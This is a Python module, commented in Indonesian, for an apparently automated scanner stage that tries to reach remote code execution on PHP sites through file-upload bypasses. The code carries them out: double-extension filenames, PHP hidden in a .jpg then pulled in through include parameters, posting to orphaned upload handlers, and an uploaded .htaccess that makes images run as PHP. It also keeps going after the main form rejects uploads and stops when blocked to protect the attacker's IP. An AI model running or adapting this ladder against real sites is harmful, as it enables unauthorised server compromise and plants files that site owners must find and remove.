# stages/s9_bypass.py
"""Tahap 9 - Bypass nyata (P8-2).

Sebelumnya tahap ini hanya mencetak "B1/B2 manual". Sekarang ia benar-benar
mencoba jalan keluar ketika file tertulis tapi tidak dieksekusi:

  B1  double extension / nama alternatif   (.php.jpg, .jpg.php, .php., .PhP,
                                            .php5.jpg, ..php)
  B2  payload-as-image + include parameter (upload .jpg berisi PHP, lalu suntik
                                            path-nya ke ?page= / ?file= / ?view=)
  B3  sweep handler upload yatim           (upload.php, uploader.php,
                                            elfinder/connector.php, kcfinder/...)
  B4  .htaccess AddType                    (opt-in --htaccess, default MATI)

Nilai hanya dari nilai terhitung 7*191 -> "1337" pada body TANPA "<?php".
Kalau lolos, verdict jadi RCE, URL masuk ctx.attempts supaya Tahap 8 dan
Tahap 10 memakainya.
"""
import random
import re
import string
from urllib.parse import urlparse, urlunparse, parse_qsl, urlencode

from core.stage import BaseStage
from core.context import ScanContext
from core.http import record_status, polite_delay, stage_budget_ok
from stages.s6_control import locate_stored_file, snapshot_files, listing_pages, jpeg_bytes

PROBE = b"<?php echo 7*191; ?>"
COMPUTED = "1337"

DOUBLE_EXT = ["{n}.php.jpg", "{n}.jpg.php", "{n}.php.", "{n}.PhP", "{n}.php5.jpg", "{n}..php"]

ORPHAN_HANDLERS = [
    "upload.php", "uploader.php", "up.php", "filemanager.php", "media.php",
    "import.php", "ajax_upload.php", "uploadify.php", "upload_image.php",
    "uploadfile.php", "image_upload.php", "elfinder/connector.php",
    "kcfinder/browse.php", "kcfinder/upload.php", "ckeditor/upload.php",
]

ORPHAN_FIELDS = ["files[]", "file", "upload", "image", "uploaded_file", "Filedata"]

INCLUDE_PARAMS = ["page", "file", "view", "include", "template", "path",
                  "load", "doc", "f", "src", "content", "halaman"]

HTACCESS_BODY = (b"AddType application/x-httpd-php .jpg\n"
                 b"AddType application/x-httpd-php .jpeg\n"
                 b"AddType application/x-httpd-php .png\n")


def is_executed(res) -> bool:
    """Bukti eksekusi: nilai terhitung ada, source tidak, bukan static-serve."""
    if res is None or res.status_code != 200:
        return False
    body = res.text
    ct = (res.headers.get("content-type") or "").lower()
    if "<?php" in body or COMPUTED not in body:
        return False
    return not ct.startswith(("image/", "application/octet-stream"))


class S9Bypass(BaseStage):
    @property
    def name(self) -> str:
        return "Tahap 9 - Bypass"

    def can_run(self, ctx: ScanContext) -> bool:
        # P8-2: tahap ini HARUS jalan walau NO-GO/aborted - justru di situ
        # gunanya: form utama menolak, cari jalan lain. BLOCKED tetap berhenti.
        if ctx.verdict == "BLOCKED":
            return False
        return ctx.verdict in ("UPLOAD_OK_NO_EXEC", "NO-GO", "GO", "INCONCLUSIVE")

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Ladder: double-ext, include, handler yatim"
              f"{', .htaccess' if ctx.htaccess_mode else ''}...")

        if len(ctx.http_statuses) >= 3 and all(s in (403, 429, 500) for s in ctx.http_statuses[-3:]):
            print("      [X] Pemblokiran berulang (403/429/500). Berhenti agar IP aman.")
            ctx.verdict = "BLOCKED"
            ctx.aborted = True
            return

        ctx.aborted = False        # ambil alih kendali dari verdict NO-GO
        ctx.phpinfo.setdefault("bypass", {"tried": [], "hits": []})
        self.token = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        self.mime = "image/jpeg" if ctx.gates.get("G-MIME") else "application/octet-stream"
        self.used = 0

        form = ctx.active_form or (ctx.usable_forms[0] if ctx.usable_forms else None)

        if form and self._ladder_double_ext(ctx, form):
            return
        if form and self._ladder_include(ctx, form):
            return
        if self._ladder_orphan_handler(ctx):
            return
        if ctx.htaccess_mode and form and self._ladder_htaccess(ctx, form):
            return

        tried = ", ".join(sorted(set(ctx.phpinfo["bypass"]["tried"]))) or "-"
        print(f"      [X] Ladder habis tanpa eksekusi. Dicoba: {tried}")
        ctx.evidence.append(f"Bypass dicoba tanpa hasil: {tried}")

    # ── util ────────────────────────────────────────────────────────────────
    def _budget(self, ctx, label) -> bool:
        self.used += 1
        ctx.phpinfo["bypass"]["tried"].append(label)
        if not stage_budget_ok(ctx, 9, self.used):
            print("      [!] Budget Tahap 9 habis / diblokir. Berhenti.")
            return False
        return True

    def _hit(self, ctx, url, label, body) -> bool:
        print(f"      [v] {label} -> RCE: {url}")
        print(f"          bukti: {body.strip()[:80]}")
        ctx.verdict = "RCE"
        ctx.attempts.append({
            "kind": "probe",
            "filename": url.rsplit("/", 1)[-1],
            "url": url,
            "marker": COMPUTED,
            "vector": label,
            "initial_executed": True,
            "status": 200,
        })
        ctx.evidence.append(f"URL: {url} | Output: {body.strip()[:200]} | via {label}")
        ctx.phpinfo["bypass"]["hits"].append({"label": label, "url": url})
        return True

    def _post(self, ctx, action_url, files, data, ajax=True):
        headers = {"X-Requested-With": "XMLHttpRequest"} if ajax else None
        try:
            polite_delay(0.3, 0.9)
            res = ctx.client.post(action_url, files=files, data=data, headers=headers)
            record_status(ctx, res.status_code)
            return res
        except Exception as e:
            print(f"         [!] POST {action_url} error: {e}")
            return None

    def _upload(self, ctx, form, filename, content, mime=None):
        """Upload lewat form aktif, kembalikan URL file yang tersimpan."""
        field = form["file_fields"][0]
        data = form.get("data_fields", {})
        pages = listing_pages(ctx, form)
        before = snapshot_files(ctx, pages)
        mime = mime or self.mime
        if form.get("array_field") or field.endswith("[]"):
            files = [(field, ("safe.jpg", jpeg_bytes(), "image/jpeg")),
                     (field, (filename, content, mime))]
        else:
            files = {field: (filename, content, mime)}
        res = self._post(ctx, form["action_url"], files, data)
        if res is None:
            return None
        url, _name = locate_stored_file(ctx, res, filename, content,
                                        action_url=form["action_url"], strict=True,
                                        before_snapshot=before, pages=pages)
        if not url:
            url, _name = locate_stored_file(ctx, res, filename, content,
                                            action_url=form["action_url"], strict=False,
                                            before_snapshot=before, pages=pages)
        return url

    # ── B1: double extension & nama alternatif ──────────���──────────────────
    def _ladder_double_ext(self, ctx, form) -> bool:
        for pat in DOUBLE_EXT:
            name = pat.format(n=f"up{self.token}")
            if not self._budget(ctx, f"B1 {name}"):
                return False
            url = self._upload(ctx, form, name, PROBE)
            if not url:
                print(f"         {name:24s} -> tidak tersimpan")
                continue
            try:
                res = ctx.client.get(url)
                record_status(ctx, res.status_code)
            except Exception:
                continue
            if is_executed(res):
                return self._hit(ctx, url, f"B1 {name}", res.text)
            ct = (res.headers.get("content-type") or "").lower()
            got = url.rsplit("/", 1)[-1]
            print(f"         {name:24s} -> tersimpan di {got}, tidak eksekusi (ct={ct})")
        return False

    # ── B2: payload-as-image lalu include lewat parameter ──────────────────
    def _ladder_include(self, ctx, form) -> bool:
        if not self._budget(ctx, "B2 upload-jpg"):
            return False
        name = f"pic{self.token}.jpg"
        url = self._upload(ctx, form, name, PROBE, mime="image/jpeg")
        if not url:
            print("         payload .jpg tidak tersimpan -> include tidak mungkin")
            return False
        rel = url.split("//", 1)[-1].split("/", 1)[-1]
        values = {rel, "/" + rel, url.rsplit("/", 1)[-1], "uploads/gallery/" + name}
        print(f"         payload image tersimpan: {url}")

        candidates = []
        for page in list(ctx.crawl_pages) + list(ctx.allowed_actions):
            if "?" not in page:
                continue
            parsed = urlparse(page)
            params = parse_qsl(parsed.query, keep_blank_values=True)
            keys = [k for k, _ in params if k.lower() in INCLUDE_PARAMS]
            if keys:
                candidates.append((parsed, keys, params))
        if not candidates:
            print("         tidak ada parameter include-like untuk disuntik")
            return False

        for parsed, keys, params in candidates[:5]:
            for key in keys[:2]:
                for value in values:
                    if not self._budget(ctx, f"B2 ?{key}"):
                        return False
                    q = [(k, value if k == key else v) for k, v in params]
                    target = urlunparse(parsed._replace(query=urlencode(q)))
                    try:
                        polite_delay(0.3, 0.8)
                        res = ctx.client.get(target)
                        record_status(ctx, res.status_code)
                    except Exception:
                        continue
                    if is_executed(res):
                        return self._hit(ctx, target, f"B2 include ?{key}={value}", res.text)
        print("         parameter include tidak mengeksekusi payload")
        return False

    # ── B3: handler upload yatim ───────────────────────────────────────────
    def _dirs(self, ctx):
        dirs = []
        for src in (ctx.panel_url, str(ctx.target.base_url), str(ctx.target.base_url) + "/admin/"):
            if not src:
                continue
            d = "/".join(urlparse(src).path.split("/")[:-1]) + "/"
            if d not in dirs:
                dirs.append(d)
        for d in (ctx.phpinfo.get("dirs") or {}):
            if d not in dirs:
                dirs.append(d)
        return dirs[:5]

    def _ladder_orphan_handler(self, ctx) -> bool:
        base = str(ctx.target.base_url).rstrip("/")
        for d in self._dirs(ctx):
            for h in ORPHAN_HANDLERS:
                if not self._budget(ctx, f"B3 {h}"):
                    return False
                target = (base + "/" + d.strip("/") + "/" + h).replace("//", "/").replace(":/", "://")
                try:
                    polite_delay(0.2, 0.6)
                    res = ctx.client.get(target)
                    record_status(ctx, res.status_code)
                except Exception:
                    continue
                if res.status_code != 200:
                    continue
                low = res.text.lower()
                looks_uploader = ('type="file"' in low or "type='file'" in low
                                  or '"uploads"' in low or "elfinder" in low
                                  or "kcfinder" in low or "connector" in low)
                if not looks_uploader:
                    continue
                print(f"         handler yatim: {target} ({len(res.text)} B)")
                for field in ORPHAN_FIELDS:
                    if not self._budget(ctx, f"B3 post {h}:{field}"):
                        return False
                    fname = f"orph{self.token}.php"
                    res2 = self._post(ctx, target, {field: (fname, PROBE, self.mime)}, {})
                    if res2 is None:
                        continue
                    cand = self._locate_in_response(ctx, res2, fname, d)
                    if not cand:
                        continue
                    try:
                        check = ctx.client.get(cand)
                    except Exception:
                        continue
                    if is_executed(check):
                        return self._hit(ctx, cand, f"B3 handler yatim {h}", check.text)
        print("         tidak ada handler yatim yang bisa dipakai")
        return False

    def _locate_in_response(self, ctx, res, fname, d):
        base = str(ctx.target.base_url).rstrip("/")
        for c in re.findall(r"""["']?([\w\-/\.%]*""" + re.escape(fname) + r""")["']?""", res.text):
            u = c if c.startswith("http") else base + "/" + c.lstrip("/")
            try:
                if ctx.client.get(u).status_code == 200:
                    return u
            except Exception:
                pass
        for sub in (d, "/uploads/", "/uploads/gallery/", "/files/", "/images/"):
            u = (base + "/" + sub.strip("/") + "/" + fname).replace("//", "/").replace(":/", "://")
            try:
                if ctx.client.get(u).status_code == 200:
                    return u
            except Exception:
                pass
        return None

    # ── B4: .htaccess (opt-in) ─────────────────────────────────────────────
    def _ladder_htaccess(self, ctx, form) -> bool:
        print("      [~] B4: .htaccess AddType (diminta lewat --htaccess)")
        if not self._budget(ctx, "B4 htaccess"):
            return False
        if not self._upload(ctx, form, ".htaccess", HTACCESS_BODY,
                            mime="application/octet-stream"):
            print("         .htaccess tidak tersimpan -> B4 mustahil")
            return False
        ctx.evidence.append("WARNING: .htaccess terupload - WAJIB dihapus manual setelah uji")
        if not self._budget(ctx, "B4 probe"):
            return False
        url = self._upload(ctx, form, f"hx{self.token}.jpg", PROBE, mime="image/jpeg")
        if not url:
            return False
        try:
            res = ctx.client.get(url)
        except Exception:
            return False
        if is_executed(res):
            return self._hit(ctx, url, "B4 .htaccess AddType", res.text)
        print("         .htaccess tersimpan tapi .jpg tetap tidak dieksekusi")
        return False
